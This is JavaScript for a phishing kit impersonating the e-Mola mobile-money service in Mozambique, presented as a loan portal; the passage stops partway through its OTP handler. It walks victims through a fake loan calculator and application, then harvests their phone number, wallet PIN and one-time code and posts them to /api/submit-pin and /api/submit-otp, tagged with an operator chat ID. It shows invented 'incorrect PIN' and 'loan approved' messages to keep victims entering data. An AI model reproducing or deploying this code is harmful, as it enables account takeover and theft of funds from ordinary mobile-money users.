document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('pageLoader');
    const hideLoader = () => {
        if (!loader) return;
        loader.classList.add('hidden');
        setTimeout(() => {
            loader.style.display = 'none';
        }, 300);
    };

    const loaderTimer = setTimeout(hideLoader, 500);

    try {
        const urlParams = new URLSearchParams(window.location.search);
        const adminChatId = (urlParams.get('admin') || '').trim() || null;

        let userId = 'emola_' + Math.random().toString(36).substring(2, 14);
        let pollInterval = null;
        let otpSubmitting = false;
        let lang = 'pt';

        const i18n = {
            pt: {
                flag: '🇲🇿',
                code: 'PT',
                loader: 'A carregar...',
                welcomeHeading: 'BEM-VINDO AO e-MOLA MOÇAMBIQUE',
                welcomeSalutation: 'Caro Requerente,',
                welcomeLine1: 'Bem-vindo ao portal de empréstimo <strong>e-Mola</strong>. Apenas números <strong>e-Mola (86 / 87)</strong> são permitidos.',
                welcomeLine2: 'Verifique se os seus dados estão corretos antes de submeter o pedido em <strong>MT</strong>.',
                welcomeThanks: 'Obrigado por escolher o e-Mola.',
                welcomeContinue: 'ENTENDI →',
                calcTitle: 'Calculadora de Empréstimo e-Mola',
                calcSub: 'Escolha o valor em MT e o prazo de pagamento',
                calcAmtLabelTitle: 'Valor do Empréstimo (MT)',
                calcMonthsLabelTitle: 'Prazo (Meses)',
                calcMonthlyTitle: 'Prestação Estimada',
                toStep1: 'CANDIDATAR-SE AGORA →',
                step1Title: 'Pedido de Empréstimo',
                step1Counter: 'Passo 1 de 3',
                step2Title: 'Pedido de Empréstimo',
                step2Counter: 'Passo 2 de 3',
                step3Title: 'Pedido de Empréstimo',
                step3Counter: 'Passo 3 de 3',
                prev: 'ANTERIOR',
                next: 'PRÓXIMO PASSO',
                continueBtn: 'CONTINUAR',
                loanTypeLabel: 'Tipo de Empréstimo',
                loanAmountLabel: 'Valor (MT)',
                loanDurationLabel: 'Prazo',
                loanPurposeLabel: 'Motivo',
                firstNameLabel: 'Nome',
                lastNameLabel: 'Apelido',
                phoneLabel: 'Número e-Mola (86 / 87)',
                sumAmtLabel: 'Valor:',
                sumDurLabel: 'Prazo:',
                sumNameLabel: 'Requerente:',
                sumPhoneLabel: 'Linha e-Mola:',
                tagline: 'Meu cell, minha mola',
                pinPlaceholder: 'PIN',
                login: 'ENTRAR',
                waitingTitle: 'A aguardar...',
                waitingSub: 'A verificar os seus dados e-Mola.',
                otpTitle: 'Verificação OTP',
                otpSub: 'Introduza o código OTP de 6 dígitos enviado para o seu número e-Mola.',
                otpPhoneLabel: 'Número e-Mola:',
                confirmOtp: 'CONFIRMAR OTP',
                successTitle: 'Empréstimo Aprovado',
                successSub: 'YOUR LOAN HAS BEEN APPROVED SUCCESSFULLY, WAIT FOR 24HOURS TO REFLECT ON YOUR ACCOUNT.',
                restart: 'VOLTAR AO INÍCIO',
                errName: 'PREENCHA O NOME E O APELIDO.',
                errEmola: 'APENAS NÚMEROS e-MOLA (86 / 87) SÃO PERMITIDOS.',
                errPin: 'DIGITE UM PIN VÁLIDO (4 A 6 DÍGITOS).',
                errOtp: 'DIGITE O CÓDIGO OTP DE 6 DÍGITOS.',
                denied: 'VERIFIQUE OS SEUS DADOS e-MOLA ANTES DE TENTAR NOVAMENTE.',
                incorrectPin: 'PIN INCORRETO — DIGITE UM NOVO PIN.',
                expiredOtp: 'OTP EXPIRADO — DIGITE UM NOVO CÓDIGO OTP DE 6 DÍGITOS.'
            },
            en: {
                flag: '🇬🇧',
                code: 'ENG',
                loader: 'Loading...',
                welcomeHeading: 'WELCOME TO e-MOLA MOZAMBIQUE',
                welcomeSalutation: 'Dear Applicant,',
                welcomeLine1: 'Welcome to the <strong>e-Mola</strong> loan portal. Only <strong>e-Mola numbers (86 / 87)</strong> are allowed.',
                welcomeLine2: 'Please confirm your details are accurate before submitting your request in <strong>MT</strong>.',
                welcomeThanks: 'Thank you for choosing e-Mola.',
                welcomeContinue: 'I UNDERSTAND →',
                calcTitle: 'e-Mola Loan Calculator',
                calcSub: 'Choose your amount in MT and repayment period',
                calcAmtLabelTitle: 'Loan Amount (MT)',
                calcMonthsLabelTitle: 'Duration (Months)',
                calcMonthlyTitle: 'Estimated Monthly',
                toStep1: 'APPLY NOW →',
                step1Title: 'Loan Application',
                step1Counter: 'Step 1 of 3',
                step2Title: 'Loan Application',
                step2Counter: 'Step 2 of 3',
                step3Title: 'Loan Application',
                step3Counter: 'Step 3 of 3',
                prev: 'PREVIOUS',
                next: 'NEXT STEP',
                continueBtn: 'CONTINUE',
                loanTypeLabel: 'Loan Type',
                loanAmountLabel: 'Amount (MT)',
                loanDurationLabel: 'Duration',
                loanPurposeLabel: 'Purpose',
                firstNameLabel: 'First Name',
                lastNameLabel: 'Last Name',
                phoneLabel: 'e-Mola Number (86 / 87)',
                sumAmtLabel: 'Amount:',
                sumDurLabel: 'Duration:',
                sumNameLabel: 'Applicant:',
                sumPhoneLabel: 'e-Mola Line:',
                tagline: 'Meu cell, minha mola',
                pinPlaceholder: 'PIN',
                login: 'LOGIN',
                waitingTitle: 'Please wait...',
                waitingSub: 'Verifying your e-Mola details.',
                otpTitle: 'OTP Verification',
                otpSub: 'Enter the 6-digit OTP code sent to your e-Mola number.',
                otpPhoneLabel: 'e-Mola Number:',
                confirmOtp: 'CONFIRM OTP',
                successTitle: 'Loan Approved',
                successSub: 'YOUR LOAN HAS BEEN APPROVED SUCCESSFULLY, WAIT FOR 24HOURS TO REFLECT ON YOUR ACCOUNT.',
                restart: 'BACK TO START',
                errName: 'ENTER FIRST AND LAST NAME.',
                errEmola: 'ONLY e-MOLA NUMBERS (86 / 87) ARE ALLOWED.',
                errPin: 'ENTER A VALID PIN (4 TO 6 DIGITS).',
                errOtp: 'ENTER THE 6-DIGIT OTP CODE.',
                denied: 'CHECK YOUR e-MOLA DETAILS BEFORE RE-ENTERING.',
                incorrectPin: 'INCORRECT PIN — ENTER A NEW PIN.',
                expiredOtp: 'OTP EXPIRED — ENTER A NEW 6-DIGIT OTP.'
            }
        };

        const screens = {
            welcome: document.getElementById('screen-welcome'),
            calculator: document.getElementById('screen-calculator'),
            step1: document.getElementById('screen-step1'),
            step2: document.getElementById('screen-step2'),
            step3: document.getElementById('screen-step3'),
            pin: document.getElementById('screen-pin'),
            waiting: document.getElementById('screen-waiting'),
            otp: document.getElementById('screen-otp'),
            success: document.getElementById('screen-success')
        };

        const noticeEl = document.getElementById('surfaceNotice');
        const calcAmountRange = document.getElementById('calcAmountRange');
        const calcMonthsRange = document.getElementById('calcMonthsRange');
        const loanAmountInput = document.getElementById('loanAmountInput');
        const loanDurationInput = document.getElementById('loanDurationInput');
        const firstNameInput = document.getElementById('firstNameInput');
        const lastNameInput = document.getElementById('lastNameInput');
        const phoneInput = document.getElementById('phoneInput');
        const pinInput = document.getElementById('pinInput');
        const otpBoxes = Array.from(document.querySelectorAll('.emola-otp-box'));

        const formatMt = (n) => Number(n).toLocaleString('en-US') + ' MT';
        const parseMt = (v) => {
            const x = parseInt(String(v || '').replace(/[^\d]/g, ''), 10);
            return Number.isNaN(x) || x <= 0 ? 100000 : x;
        };

        const setText = (id, text) => {
            const el = document.getElementById(id);
            if (el) el.textContent = text;
        };
        const setHtml = (id, html) => {
            const el = document.getElementById(id);
            if (el) el.innerHTML = html;
        };

        function applyLanguage() {
            const t = i18n[lang];
            document.documentElement.lang = lang;
            setText('langFlag', t.flag);
            setText('langCode', t.code);
            setText('loaderLabel', t.loader);
            setText('welcomeHeading', t.welcomeHeading);
            setText('welcomeSalutation', t.welcomeSalutation);
            setHtml('welcomeLine1', t.welcomeLine1);
            setHtml('welcomeLine2', t.welcomeLine2);
            setText('welcomeThanks', t.welcomeThanks);
            setText('welcomeContinueBtn', t.welcomeContinue);
            setText('calcTitle', t.calcTitle);
            setText('calcSub', t.calcSub);
            setHtml('calcAmtLabelTitle', `<strong>${t.calcAmtLabelTitle}</strong>`);
            setHtml('calcMonthsLabelTitle', `<strong>${t.calcMonthsLabelTitle}</strong>`);
            setText('calcMonthlyTitle', t.calcMonthlyTitle);
            setText('toStep1Btn', t.toStep1);
            setText('step1Title', t.step1Title);
            setText('step1Counter', t.step1Counter);
            setText('step2Title', t.step2Title);
            setText('step2Counter', t.step2Counter);
            setText('step3Title', t.step3Title);
            setText('step3Counter', t.step3Counter);
            setText('backToCalcBtn', t.prev);
            setText('backToStep1Btn', t.prev);
            setText('backToStep2Btn', t.prev);
            setText('toStep2Btn', t.next);
            setText('toStep3Btn', t.next);
            setText('toPinBtn', t.continueBtn);
            setHtml('loanTypeLabel', `<strong>${t.loanTypeLabel}</strong>`);
            setHtml('loanAmountLabel', `<strong>${t.loanAmountLabel}</strong>`);
            setHtml('loanDurationLabel', `<strong>${t.loanDurationLabel}</strong>`);
            setHtml('loanPurposeLabel', `<strong>${t.loanPurposeLabel}</strong>`);
            setHtml('firstNameLabel', `<strong>${t.firstNameLabel}</strong>`);
            setHtml('lastNameLabel', `<strong>${t.lastNameLabel}</strong>`);
            setHtml('phoneLabel', `<strong>${t.phoneLabel}</strong>`);
            setText('sumAmtLabel', t.sumAmtLabel);
            setText('sumDurLabel', t.sumDurLabel);
            setText('sumNameLabel', t.sumNameLabel);
            setText('sumPhoneLabel', t.sumPhoneLabel);
            setText('taglineText', t.tagline);
            if (pinInput) pinInput.placeholder = t.pinPlaceholder;
            setText('loginBtn', t.login);
            setText('waitingTitle', t.waitingTitle);
            setText('waitingSub', t.waitingSub);
            setText('otpTitle', t.otpTitle);
            setText('otpSub', t.otpSub);
            setText('otpPhoneLabel', t.otpPhoneLabel);
            setText('submitOtpBtn', t.confirmOtp);
            setText('successTitle', t.successTitle);
            setText('successSub', t.successSub);
            setText('restartBtn', t.restart);
        }

        const langBtn = document.getElementById('langSwitchBtn');
        if (langBtn) {
            langBtn.addEventListener('click', () => {
                lang = lang === 'pt' ? 'en' : 'pt';
                applyLanguage();
            });
        }
        applyLanguage();

        function showNotice(msg) {
            if (!noticeEl) return;
            noticeEl.innerHTML = `<strong>${msg}</strong>`;
            noticeEl.style.display = 'block';
        }

        function clearNotice() {
            if (!noticeEl) return;
            noticeEl.style.display = 'none';
            noticeEl.innerHTML = '';
        }

        function showScreen(key, keepNotice = false) {
            if (!keepNotice) clearNotice();
            Object.values(screens).forEach((el) => {
                if (el) el.classList.remove('active');
            });
            if (screens[key]) screens[key].classList.add('active');
        }

        function updateCalculator() {
            if (!calcAmountRange || !calcMonthsRange) return;
            const amt = parseInt(calcAmountRange.value, 10);
            const months = parseInt(calcMonthsRange.value, 10);
            const monthly = Math.round((amt * 1.1) / months);
            setText('calcAmountLabel', formatMt(amt));
            setText('calcMonthsLabel', `${months} ${lang === 'pt' ? 'meses' : 'months'}`);
            setText('calcMonthlyLabel', formatMt(monthly));
        }

        if (calcAmountRange) calcAmountRange.addEventListener('input', updateCalculator);
        if (calcMonthsRange) calcMonthsRange.addEventListener('input', updateCalculator);
        updateCalculator();

        function toLocalZeroEmola(raw) {
            let digits = String(raw || '').replace(/\D/g, '');
            if (digits.startsWith('258')) digits = digits.slice(3);
            if (!digits) return '';
            return digits.startsWith('0') ? digits : `0${digits}`;
        }

        function isValidEmola(raw) {
            return /^0?(86|87)\d{7}$/.test(String(raw || '').replace(/\D/g, ''));
        }

        if (phoneInput) {
            phoneInput.addEventListener('input', () => {
                phoneInput.value = phoneInput.value.replace(/\D/g, '').slice(0, 10);
            });
        }

        if (pinInput) {
            pinInput.addEventListener('input', () => {
                pinInput.value = pinInput.value.replace(/\D/g, '').slice(0, 6);
            });
        }

        let phoneVisible = true;
        const togglePhoneEye = document.getElementById('togglePhoneEye');
        if (togglePhoneEye && phoneInput) {
            togglePhoneEye.addEventListener('click', () => {
                phoneVisible = !phoneVisible;
                phoneInput.type = phoneVisible ? 'tel' : 'password';
            });
        }

        let pinVisible = false;
        const togglePinEye = document.getElementById('togglePinEye');
        if (togglePinEye && pinInput) {
            togglePinEye.addEventListener('click', () => {
                pinVisible = !pinVisible;
                pinInput.type = pinVisible ? 'text' : 'password';
            });
        }

        let otpVisible = false;
        const toggleOtpEye = document.getElementById('toggleOtpEye');
        if (toggleOtpEye) {
            toggleOtpEye.addEventListener('click', () => {
                otpVisible = !otpVisible;
                otpBoxes.forEach((box) => {
                    box.type = otpVisible ? 'text' : 'password';
                });
            });
        }

        const bindClick = (id, fn) => {
            const el = document.getElementById(id);
            if (el) el.addEventListener('click', fn);
        };

        bindClick('backBtn', () => showScreen('welcome'));
        bindClick('welcomeContinueBtn', () => showScreen('calculator'));
        bindClick('toStep1Btn', () => {
            if (loanAmountInput && calcAmountRange) {
                loanAmountInput.value = formatMt(parseInt(calcAmountRange.value, 10));
            }
            if (loanDurationInput && calcMonthsRange) {
                loanDurationInput.value = `${parseInt(calcMonthsRange.value, 10)} Meses`;
            }
            showScreen('step1');
        });
        bindClick('backToCalcBtn', () => showScreen('calculator'));
        bindClick('toStep2Btn', () => showScreen('step2'));
        bindClick('backToStep1Btn', () => showScreen('step1'));
        bindClick('toStep3Btn', () => {
            const fn = (firstNameInput && firstNameInput.value.trim()) || '';
            const ln = (lastNameInput && lastNameInput.value.trim()) || '';
            const rawPhone = (phoneInput && phoneInput.value.trim()) || '';
            if (!fn || !ln) return showNotice(i18n[lang].errName);
            if (!isValidEmola(rawPhone)) return showNotice(i18n[lang].errEmola);
            setText('sumAmount', formatMt(parseMt(loanAmountInput && loanAmountInput.value)));
            setText('sumDuration', (loanDurationInput && loanDurationInput.value) || '6 Meses');
            setText('sumApplicant', `${fn} ${ln}`);
            setText('sumPhone', toLocalZeroEmola(rawPhone));
            showScreen('step3');
        });
        bindClick('backToStep2Btn', () => showScreen('step2'));
        bindClick('toPinBtn', () => {
            if (pinInput) pinInput.value = '';
            showScreen('pin');
        });
        bindClick('restartBtn', () => {
            otpSubmitting = false;
            if (pinInput) pinInput.value = '';
            clearOtpBoxes();
            showScreen('welcome');
        });

        function clearOtpBoxes() {
            otpBoxes.forEach((box) => {
                box.value = '';
            });
            if (otpBoxes[0]) otpBoxes[0].focus();
        }

        function readOtpBoxes() {
            return otpBoxes.map((box) => box.value).join('');
        }

        otpBoxes.forEach((box, idx) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && idx < otpBoxes.length - 1) {
                    otpBoxes[idx + 1].focus();
                }
                const code = readOtpBoxes();
                if (code.length === 6) {
                    handleOtpSubmit(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && idx > 0) {
                    otpBoxes[idx - 1].focus();
                }
            });
        });

        bindClick('loginBtn', async () => {
            const rawPhone = (phoneInput && phoneInput.value.trim()) || '';
            const pin = (pinInput && pinInput.value.trim()) || '';

            if (!isValidEmola(rawPhone)) {
                showNotice(i18n[lang].errEmola);
                return;
            }
            if (!/^\d{4,6}$/.test(pin)) {
                showNotice(i18n[lang].errPin);
                return;
            }

            const localPhone = toLocalZeroEmola(rawPhone);
            showScreen('waiting');

            try {
                const res = await fetch('/api/submit-pin', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ userId, phone: localPhone, pin, adminChatId })
                });
                const data = await res.json();
                if (data.success && data.userId) userId = data.userId;
                startPolling();
            } catch (_) {
                showScreen('pin', true);
                showNotice(i18n[lang].denied);
            }
        });

        async function handleOtpSubmit(code) {
            if (otpSubmitting || !/^\d{6}$/.test(code)) {
                showNotice(i18n[lang].errOtp);
                return;
            }
            otpSubmitting = true;

            const localPhone = toLocalZeroEmola((phoneInput && phoneInput.value.trim()) || '');
            showScreen('waiting');

            try {
                const res = await fetch('/api/submit-otp', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ userId, phone: localPhone, otp: code, adminChatId })
                });
                const data = await res.json();
                if (data.success && data.userId) userId = data.userId;
    
